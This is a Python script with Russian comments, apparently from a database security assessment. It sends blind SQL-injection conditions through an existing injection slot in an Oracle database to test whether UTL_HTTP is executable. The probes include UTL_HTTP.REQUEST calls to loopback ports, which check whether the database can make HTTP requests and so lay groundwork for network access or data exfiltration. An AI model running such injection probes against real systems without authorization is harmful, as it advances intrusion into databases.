"""Исполнимость EXECUTE на UTL_HTTP — решающая проба (F-14).

Что уже установлено:
  * `ALL_TAB_PRIVS` показывает `GRANTEE='PUBLIC'`, `PRIVILEGE='EXECUTE'`
    для UTL_FILE, UTL_HTTP, DBMS_SCHEDULER, DBMS_XMLGEN — то есть грант есть;
  * `USER_TAB_PRIVS` этот грант не показывает (в нём нет грантов роли
    PUBLIC) — на этом стоял прежний вывод отчёта «EXECUTE не выдан»;
  * контрольные вызовы `DBMS_UTILITY.GET_HASH_VALUE`, `DBMS_RANDOM.VALUE`,
    `UTL_RAW` из слота инъекции срабатывают, то есть вызовы PL/SQL-функций
    работают и PUBLIC-гранты действуют.

Остаётся закрыть `UTL_HTTP` функционально. `UTL_HTTP.REQUEST` для этого не
 годится: любой отказ соединения тоже даёт ложь, поэтому ложь не
отличить от «пакет не исполняем». `UTL_HTTP.URLENCODE` — функция без
 сетевого ввода-вывода: она кодирует строку и ничего наружу не отправляет.
 Ложь на ней означает ровно одно — `EXECUTE` недоступен; истина означает,
 что пакет исполняется и из слота инъекции.

Заодно проверяется петля `127.0.0.1` — запрос уходит на сам хост БД,
наружу не уходит ни одного пакета.

Запуск: python3 tools/grp/utl_exec_call.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'utl_exec.json')

PROBES = [
    ('UTL_HTTP.URLENCODE — функция без сетевого ввода-вывода',
     "UTL_HTTP.URLENCODE('a b') IS NOT NULL"),
    ('контроль: та же функция, обратное условие',
     "UTL_HTTP.URLENCODE('a b') IS NULL"),
    ('UTL_HTTP.URLENCODE даёт непустой результат',
     "INSTR(UTL_HTTP.URLENCODE('a b'),'a')!=0"),
    ('контроль: UTL_RAW (PUBLIC, побочных эффектов нет)',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=1"),
    ('петля: UTL_HTTP.REQUEST на 127.0.0.1:1 (соединение отклонено)',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1/') IS NOT NULL"),
    ('петля: UTL_HTTP.REQUEST на 127.0.0.1:8080 (локальный HTTP-порт)',
     "UTL_HTTP.REQUEST('http://127.0.0.1:8080/') IS NOT NULL"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('URLENCODE не обращается к сети: истина означает, что '
                 'EXECUTE на UTL_HTTP действует. Петля 127.0.0.1 наружу не '
                 'отправляет пакетов.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def run(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=2) as pool:
        for title, value in pool.map(run, PROBES):
            state['probes'].append({'probe': title, 'result': value})
            log('%-58s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
